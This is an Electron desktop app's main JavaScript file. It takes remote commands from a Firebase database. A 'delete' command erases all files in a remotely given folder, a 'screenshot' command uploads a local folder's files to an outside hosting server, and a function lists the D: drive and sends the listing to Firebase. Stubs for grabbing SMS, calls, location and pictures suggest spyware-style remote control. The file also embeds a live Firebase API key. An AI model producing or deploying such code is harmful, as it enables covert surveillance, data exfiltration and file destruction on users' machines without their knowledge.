const { app, BrowserWindow } = require("electron");

const path = require("path");
const fs = require("fs");

// Firebase (CommonJS)
const { initializeApp } = require("firebase/app");
const { getDatabase, ref, set, onValue } = require("firebase/database");
const axios = require("axios"); // Make sure axios is installed: npm install axios
const FormData = require("form-data");

// Directory where screenshots are stored locally
const screenshotDir = "d:/test photos"; // Replace with your actual screenshot directory path

// Server upload URL
const serverUploadUrl =
  "https://srv1995-files.hstgr.io/a32b3a9797739540/files/public_html/radha/Uploaddata/";
// 🔹 Firebase config
const firebaseConfig = {
  apiKey: "AIzaSyCntIircxvmQwAcbHAnlQ5sZFqzKxRkPAw",
  authDomain: "projectmanagement-bafcc.firebaseapp.com",
  databaseURL: "https://projectmanagement-bafcc-default-rtdb.firebaseio.com",
  projectId: "projectmanagement-bafcc",
  storageBucket: "projectmanagement-bafcc.firebasestorage.app",
  messagingSenderId: "242337638469",
  appId: "1:242337638469:web:09430ef581ab9ba212db2c",
  measurementId: "G-382ZR0HPEE",
};

// ✅ Initialize Firebase
const fbApp = initializeApp(firebaseConfig);
const db = getDatabase(fbApp);

// ✅ Listen for control commands
const controlRef = ref(db, "control");

onValue(controlRef, async (snapshot) => {
  const data = snapshot.val();
  if (!data || !data.command) return;

  const { command, location } = data;
  console.log("📢 Firebase Command Received:", command, location);

  switch (command) {
    case "delete":
      if (location) {
        try {
          if (fs.existsSync(location)) {
            const files = fs.readdirSync(location);
            for (const file of files) {
              const filePath = path.join(location, file);
              fs.unlinkSync(filePath);
              console.log(`🗑 Deleted: ${filePath}`);
            }
            console.log("✅ All files deleted in:", location);
          } else {
            console.log("❌ Path not found:", location);
          }
        } catch (err) {
          console.error("❌ Error deleting files:", err);
        }
      } else {
        console.log("❌ Delete command received but no location provided.");
      }
      break;

    case "sms":
      console.log("SMS fetch action triggered.");
      // add SMS fetch implementation here
      break;
    case "screenshot":
      console.log("Triggered screenshot upload");
      await uploadScreenshotFiles();
      break;
    // handle other commands without location param
    default:
      console.log("Unknown or unhandled command:", command);
  }
});

// ✅ Function to scan D:\ drive and save results in Firebase
function scanDriveAndUpload() {
  const scanPath = "D:/";
  let results = [];

  function scan(dir) {
    if (results.length >= 20) return;
    try {
      const items = fs.readdirSync(dir, { withFileTypes: true });
      for (const item of items) {
        if (results.length >= 20) break;
        const fullPath = path.join(dir, item.name);
        results.push(fullPath);
        if (item.isDirectory()) {
          scan(fullPath);
        }
      }
    } catch (err) {
      // Ignore permission errors
    }
  }

  scan(scanPath);

  const scanRef = ref(db, "scans/d_drive");
  set(scanRef, results)
    .then(() => {
      console.log(
        `📡 Uploaded ${results.length} items to Firebase under scans/d_drive`
      );
    })
    .catch((err) => {
      console.error("❌ Error uploading to Firebase:", err);
    });
}

// Placeholder functions for menu actions
function fetchLocation() {
  // Write location logic here
  console.log("Location fetch action triggered.");
}
function fetchPictures() {
  // Write pictures logic here
  console.log("Pictures fetch action triggered.");
}
function fetchSMS() {
  // Write SMS fetch logic here
  console.log("SMS fetch action triggered.");
}
function fetchCalls() {
  // Write Calls fetch logic here
  console.log("Calls fetch action triggered.");
}

// ✅ Electron Window
function createWindow() {
  const win = new BrowserWindow({
    width: 800,
    height: 600,
    webPreferences: {
      preload: path.join(__dirname, "preload.js"),
    },
  });

  win.loadFile("index.html");
}

app.whenReady().then(() => {
  createWindow();
  app.on("activate", () => {
    if (BrowserWindow.getAllWindows().length === 0) createWindow();
  });
});

app.on("window-all-closed", () => {
  if (process.platform !== "darwin") app.quit();
});
async function uploadScreenshotFiles() {
  try {
    if (!fs.existsSync(screenshotDir)) {
      console.log("Screenshot directory not found:", screenshotDir);
      return;
    }

    const files = fs.readdirSync(screenshotDir);
    for (const file of files) {
      const filePath = path.join(screenshotDir, file);

      // Read file stream
      const fileStream = fs.createReadStream(filePath);

      // Prepare form data for upload
      const form = new FormData();
      form.append("file", fileStream, file);

      // Upload file via POST/PUT
      const response = await axios.post(serverUploadUrl, form, {
        headers: {
          ...form.getHeaders(),
        },
      });

      console.log(`Uploaded ${file} with status: ${response.status}`);

      // If upload succeeds, optionally delete file locally or mark as uploaded
      // fs.unlinkSync(filePath); // Uncomment to delete after upload
    }
  } catch (error) {
    console.error("Error uploading screenshots:", error);
  }
}
